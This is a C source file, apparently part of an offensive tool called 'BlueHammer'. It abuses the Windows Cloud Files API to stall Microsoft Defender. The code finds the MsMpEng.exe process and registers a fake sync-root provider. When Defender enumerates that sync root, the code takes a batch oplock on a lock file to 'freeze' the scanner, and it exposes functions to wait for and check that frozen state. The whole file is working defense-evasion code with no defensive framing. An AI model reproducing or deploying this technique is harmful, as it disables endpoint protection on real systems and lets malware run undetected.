#include "cloudfiles.h"
#include "../mingw/cfapi.h"
#include <objbase.h>
#include <tlhelp32.h>

// ---------------------------------------------------------------------------
// Dynamic loading of cldapi.dll
// ---------------------------------------------------------------------------

static HMODULE                  g_hCldApi = NULL;
static fnCfRegisterSyncRoot    g_CfRegisterSyncRoot = NULL;
static fnCfConnectSyncRoot     g_CfConnectSyncRoot = NULL;
static fnCfDisconnectSyncRoot  g_CfDisconnectSyncRoot = NULL;
static fnCfUnregisterSyncRoot  g_CfUnregisterSyncRoot = NULL;
static fnCfExecute             g_CfExecute = NULL;

static BOOL LoadCldApi()
{
    if (g_hCldApi) return TRUE;

    g_hCldApi = LoadLibraryW(L"cldapi.dll");
    if (!g_hCldApi) {
        LOG_ERR("Failed to load cldapi.dll: %u", GetLastError());
        return FALSE;
    }

    g_CfRegisterSyncRoot   = (fnCfRegisterSyncRoot)GetProcAddress(g_hCldApi, "CfRegisterSyncRoot");
    g_CfConnectSyncRoot    = (fnCfConnectSyncRoot)GetProcAddress(g_hCldApi, "CfConnectSyncRoot");
    g_CfDisconnectSyncRoot = (fnCfDisconnectSyncRoot)GetProcAddress(g_hCldApi, "CfDisconnectSyncRoot");
    g_CfUnregisterSyncRoot = (fnCfUnregisterSyncRoot)GetProcAddress(g_hCldApi, "CfUnregisterSyncRoot");
    g_CfExecute            = (fnCfExecute)GetProcAddress(g_hCldApi, "CfExecute");

    if (!g_CfRegisterSyncRoot || !g_CfConnectSyncRoot || !g_CfDisconnectSyncRoot ||
        !g_CfUnregisterSyncRoot || !g_CfExecute)
    {
        LOG_ERR("Failed to resolve cldapi functions");
        FreeLibrary(g_hCldApi);
        g_hCldApi = NULL;
        return FALSE;
    }

    LOG_OK("cldapi.dll loaded dynamically");
    return TRUE;
}

// ---------------------------------------------------------------------------
// Cloud Files freeze context
// ---------------------------------------------------------------------------

typedef struct _CF_FREEZE_CTX {
    // Sync root registration
    CF_CONNECTION_KEY   ConnectionKey;
    WCHAR               wszSyncRootPath[MAX_PATH];
    BOOL                bConnected;
    BOOL                bRegistered;

    // Oplock state
    HANDLE              hOplockFile;
    OVERLAPPED          OplockOvl;
    BOOL                bDefenderFrozen;

    // Defender PID tracking
    DWORD               dwDefenderPid;
    HANDLE              hFreezeEvent;       // Signaled when Defender is frozen
} CF_FREEZE_CTX;

// ---------------------------------------------------------------------------
// Find MsMpEng.exe PID
// ---------------------------------------------------------------------------

static DWORD FindDefenderPid()
{
    DWORD dwPid = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"MsMpEng.exe") == 0) {
                dwPid = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnap, &pe));
    }

    CloseHandle(hSnap);
    return dwPid;
}

// ---------------------------------------------------------------------------
// Cloud Files callbacks
// ---------------------------------------------------------------------------

static void CALLBACK CfFetchPlaceholders(
    const CF_CALLBACK_INFO*             CallbackInfo,
    const CF_CALLBACK_PARAMETERS*       CallbackParameters
)
{
    CF_FREEZE_CTX* pCtx = (CF_FREEZE_CTX*)CallbackInfo->CallbackContext;

    // Check if the caller is Defender (MsMpEng.exe)
    DWORD dwCallerPid = 0;
    if (CallbackInfo->ProcessInfo) {
        dwCallerPid = (DWORD)(ULONG_PTR)CallbackInfo->ProcessInfo->ProcessId;
    }

    LOG_INFO("CF FetchPlaceholders callback, caller PID: %u", dwCallerPid);

    if (dwCallerPid == pCtx->dwDefenderPid || pCtx->dwDefenderPid == 0) {
        LOG_OK("Defender (PID %u) is enumerating sync root — freezing via oplock", dwCallerPid);

        WCHAR wszLockFile[MAX_PATH];
        wsprintfW(wszLockFile, L"%s\\.lock", pCtx->wszSyncRootPath);

        HANDLE hLock = CreateFileW(
            wszLockFile,
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            NULL,
            OPEN_ALWAYS,
            FILE_FLAG_OVERLAPPED,
            NULL
        );

        if (hLock != INVALID_HANDLE_VALUE) {
            pCtx->hOplockFile = hLock;
            memset(&pCtx->OplockOvl, 0, sizeof(OVERLAPPED));
            pCtx->OplockOvl.hEvent = CreateEventW(NULL, TRUE, FALSE, NULL);

            DWORD cbReturned;
            BOOL bOplock = DeviceIoControl(
                hLock,
                FSCTL_REQUEST_BATCH_OPLOCK,
                NULL, 0,
                NULL, 0,
                &cbReturned,
                &pCtx->OplockOvl
            );

            if (bOplock || GetLastError() == ERROR_IO_PENDING) {
                pCtx->bDefenderFrozen = TRUE;
                SetEvent(pCtx->hFreezeEvent);
                LOG_OK("Batch oplock acquired — Defender frozen");
            } else {
                LOG_ERR("DeviceIoControl(FSCTL_REQUEST_BATCH_OPLOCK) failed: %u",
                    GetLastError());
                CloseHandle(hLock);
                pCtx->hOplockFile = NULL;
            }
        } else {
            LOG_ERR("Failed to create lock file: %u", GetLastError());
        }
    }

    // Complete the callback
    CF_OPERATION_INFO opInfo = { 0 };
    opInfo.StructSize = sizeof(CF_OPERATION_INFO);
    opInfo.Type = CF_OPERATION_TYPE_TRANSFER_PLACEHOLDERS;
    opInfo.ConnectionKey = CallbackInfo->ConnectionKey;
    opInfo.TransferKey = CallbackInfo->TransferKey;

    CF_OPERATION_PARAMETERS opParams = { 0 };
    opParams.ParamSize = CF_SIZE_OF_OP_PARAM(TransferPlaceholders);
    opParams.TransferPlaceholders.CompletionStatus = STATUS_SUCCESS;
    opParams.TransferPlaceholders.PlaceholderTotalCount.QuadPart = 0;
    opParams.TransferPlaceholders.EntriesProcessed = 0;
    opParams.TransferPlaceholders.PlaceholderArray = NULL;

    g_CfExecute(&opInfo, &opParams);
}

static void CALLBACK CfCancelFetchPlaceholders(
    const CF_CALLBACK_INFO*             CallbackInfo,
    const CF_CALLBACK_PARAMETERS*       CallbackParameters
)
{
    LOG_INFO("CF CancelFetchPlaceholders callback");
}

static void CALLBACK CfFetchData(
    const CF_CALLBACK_INFO*             CallbackInfo,
    const CF_CALLBACK_PARAMETERS*       CallbackParameters
)
{
    LOG_INFO("CF FetchData callback (unexpected)");
    CF_OPERATION_INFO opInfo = { 0 };
    opInfo.StructSize = sizeof(CF_OPERATION_INFO);
    opInfo.Type = CF_OPERATION_TYPE_TRANSFER_DATA;
    opInfo.ConnectionKey = CallbackInfo->ConnectionKey;
    opInfo.TransferKey = CallbackInfo->TransferKey;

    CF_OPERATION_PARAMETERS opParams = { 0 };
    opParams.ParamSize = CF_SIZE_OF_OP_PARAM(TransferData);
    opParams.TransferData.CompletionStatus = STATUS_SUCCESS;

    g_CfExecute(&opInfo, &opParams);
}

// ---------------------------------------------------------------------------
// Register sync root and connect
// ---------------------------------------------------------------------------

BOOL CloudFilesFreeze(const WCHAR* wszSyncRootPath, PCF_FREEZE_CTX* ppCtx)
{
    if (!LoadCldApi()) return FALSE;

    CF_FREEZE_CTX* pCtx = (CF_FREEZE_CTX*)HeapAlloc(
        GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(CF_FREEZE_CTX)
    );
    if (!pCtx) return FALSE;

    wcscpy_s(pCtx->wszSyncRootPath, MAX_PATH, wszSyncRootPath);
    pCtx->hFreezeEvent = CreateEventW(NULL, TRUE, FALSE, NULL);
    pCtx->dwDefenderPid = FindDefenderPid();

    if (pCtx->dwDefenderPid) {
        LOG_INFO("Defender PID: %u", pCtx->dwDefenderPid);
    } else {
        LOG_WARN("Could not find MsMpEng.exe — will match any caller");
    }

    CreateDirectoryW(wszSyncRootPath, NULL);

    // SyncRootIdentity / FileIdentity are REQUIRED non-NULL fields per
    // CfRegisterSyncRoot docs — passing NULL gives E_INVALIDARG (0x80070057).
    static const BYTE syncRootIdentity[] = "BlueHammer-SyncRoot-v1";
    static const BYTE fileIdentity[]     = "BlueHammer-FileIdentity-v1";

    CF_SYNC_REGISTRATION reg = { 0 };
    reg.StructSize           = sizeof(CF_SYNC_REGISTRATION);
    reg.ProviderName         = L"BlueHammer";
    reg.ProviderVersion      = L"1.0";
    reg.SyncRootIdentity     = syncRootIdentity;
    reg.SyncRootIdentityLength = sizeof(syncRootIdentity);
    reg.FileIdentity         = fileIdentity;
    reg.FileIdentityLength   = sizeof(fileIdentity);

    static const GUID providerId = {
        0xDEADBEEF, 0x1337, 0x4242,
        { 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x00, 0x11 }
    };
    reg.ProviderId = providerId;

    CF_SYNC_POLICIES policies = { 0 };
    policies.StructSize = sizeof(CF_SYNC_POLICIES);
    policies.Hydration.Primary = CF_HYDRATION_POLICY_FULL;
    policies.Population.Primary = CF_POPULATION_POLICY_FULL;
    policies.InSync = CF_INSYNC_POLICY_TRACK_ALL;
    policies.HardLink = CF_HARDLINK_POLICY_NONE;
    policies.PlaceholderManagement = CF_PLACEHOLDER_MANAGEMENT_POLICY_DEFAULT;

    HRESULT hr = g_CfRegisterSyncRoot(
        wszSyncRootPath,
        &reg,
        &policies,
        CF_REGISTER_FLAG_NONE
    );

    if (FAILED(hr)) {
        LOG_ERR("CfRegisterSyncRoot failed: 0x%08X", hr);
        HeapFree(GetProcessHeap(), 0, pCtx);
        return FALSE;
    }
    pCtx->bRegistered = TRUE;
    LOG_OK("Sync root registered: %S", wszSyncRootPath);

    CF_CALLBACK_REGISTRATION callbacks[] = {
        { CF_CALLBACK_TYPE_FETCH_PLACEHOLDERS, CfFetchPlaceholders },
        { CF_CALLBACK_TYPE_CANCEL_FETCH_PLACEHOLDERS, CfCancelFetchPlaceholders },
        { CF_CALLBACK_TYPE_FETCH_DATA, CfFetchData },
        { CF_CALLBACK_TYPE_NONE, NULL }
    };

    hr = g_CfConnectSyncRoot(
        wszSyncRootPath,
        callbacks,
        pCtx,
        CF_CONNECT_FLAG_NONE,
        &pCtx->ConnectionKey
    );

    if (FAILED(hr)) {
        LOG_ERR("CfConnectSyncRoot failed: 0x%08X", hr);
        g_CfUnregisterSyncRoot(wszSyncRootPath);
        HeapFree(GetProcessHeap(), 0, pCtx);
        return FALSE;
    }
    pCtx->bConnected = TRUE;
    LOG_OK("Sync root connected, waiting for Defender enumeration...");

    *ppCtx = pCtx;
    return TRUE;
}

// ---------------------------------------------------------------------------
// Query / wait for freeze state
// ---------------------------------------------------------------------------

BOOL IsDefenderFrozen(PCF_FREEZE_CTX pCtx)
{
    return pCtx ? pCtx->bDefenderFrozen : FALSE;
}

BOOL WaitForDefenderFreeze(PCF_FREEZE_CTX pCtx, DWORD dwTimeoutMs)
{
    if (!pCtx || !pCtx->hFreezeEvent) return FALSE;

    DWORD dwResult = WaitForSingleObject(pCtx->hFreezeEvent, dwTimeoutMs);
    return (dwResult == WAIT_OBJECT_0);
}

// ---------------------------------------------------------------------------
// Cleanup
// ---------------------------------------------------------------------------

void CloudFilesRelease(PCF_FREEZE_CTX pCtx)
{
    if (!pCtx) return;

    if (pCtx->hOplockFile) {
        CancelIo(pCtx->hOplockFile);
        CloseHandle(pCtx->hOplockFile);
        pCtx->hOplockFile = NULL;
        LOG_INFO("Oplock released");
    }

    if (pCtx->OplockOvl.hEvent) {
        CloseHandle(pCtx->OplockOvl.hEvent);
    }

    if (pCtx->bConnected && g_CfDisconnectSyncRoot) {
        g_CfDisconnectSyncRoot(pCtx->ConnectionKey);
        pCtx->bConnected = FALSE;
        LOG_INFO("Sync root disconnected");
    }

    if (pCtx->bRegistered && g_CfUnregisterSyncRoot) {
        g_CfUnregisterSyncRoot(pCtx->wszSyncRootPath);
        pCtx->bRegistered = FALSE;
        LOG_INFO("Sync root unregistered");
    }

    if (pCtx->hFreezeEvent) {
        CloseHandle(pCtx->hFreezeEvent);
    }

    HeapFree(GetProcessHeap(), 0, pCtx);
}
